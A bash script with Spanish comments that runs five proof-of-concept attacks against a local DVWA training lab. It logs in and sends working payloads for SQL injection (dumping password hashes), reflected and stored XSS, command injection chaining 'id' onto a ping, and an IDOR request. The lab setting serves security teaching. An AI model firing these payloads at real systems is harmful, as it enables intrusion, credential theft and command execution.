#!/usr/bin/env bash
# =============================================================================
# 01 - Los cinco PoC del estado vulnerable
# MAQUINA : gw (lab-gw)
# ORDEN   : primero. Debe correr contra el commit e531814 (baseline vulnerable).
# RESULT  : 4 hashes MD5, script reflejado, script almacenado, uid=33(www-data)
#           y el JSON con los cinco usuarios obtenido con un usuario sin rol admin
# =============================================================================
# Todos los PoC usan curl con la cookie de sesion porque DVWA exige login y
# token CSRF. login() hace: pedir login.php, extraer user_token y postear.
set -uo pipefail

BASE=http://127.0.0.1/dvwa

login() {
    local user="$1" pass="$2" jar="$3" token
    rm -f "$jar"
    curl -s -c "$jar" "$BASE/login.php" -o /tmp/lp.html
    # El token esta en <input type="hidden" name="user_token" value="...">
    token=$(grep -oP "name=.user_token. value=.\K[a-f0-9]+" /tmp/lp.html | head -1)
    curl -s -b "$jar" -c "$jar" -X POST \
        -d "username=$user&password=$pass&Login=Login&user_token=$token" \
        -o /dev/null "$BASE/login.php"
}
login admin password /tmp/c      # victima autenticada normal
login gordonb abc123 /tmp/g      # usuario SIN rol admin, para el IDOR

echo "=== 1. SQL Injection (A03 / CWE-89) ==="
# union select mete una consulta propia; # comenta el resto del SQL original
curl -s -b /tmp/c "$BASE/vulnerabilities/sqli/?id=1%27%20UNION%20SELECT%20user,password%20FROM%20users%23&Submit=Submit" \
    | grep -oE "(admin|[a-f0-9]{32})" | sort -u
echo

echo "=== 2. XSS reflejado (A03 / CWE-79) ==="
# --data-urlencode codifica el payload sin romper el query string
curl -s -b /tmp/c --get --data-urlencode "name=<script>alert(document.cookie)</script>" \
    "$BASE/vulnerabilities/xss_r/" | grep -o "<pre>.*</pre>"
echo

echo "=== 3. XSS almacenado (A03 / CWE-79) ==="
curl -s -b /tmp/c -X POST \
    --data-urlencode "txtName=<script>alert(1)</script>" \
    --data-urlencode "mtxMessage=hola" \
    --data-urlencode "btnSign=Sign Guestbook" \
    "$BASE/vulnerabilities/xss_s/" -o /dev/null
curl -s -b /tmp/c "$BASE/vulnerabilities/xss_s/" | grep -o "<script>alert(1)</script>" | head -1
echo

echo "=== 4. Command Injection (A03 / CWE-78) ==="
# el ; encadena un segundo comando al ping
curl -s -b /tmp/c -X POST -d "ip=127.0.0.1;id&Submit=Submit" \
    "$BASE/vulnerabilities/exec/" | grep -oE "uid=[^<]*"
echo

echo "=== 5. IDOR / Authorisation Bypass (A01 / CWE-639) ==="
# gordonb no es admin y sin embargo recibe todos los usuarios
curl -s -b /tmp/g "$BASE/vulnerabilities/authbypass/get_user_data.php"
echo
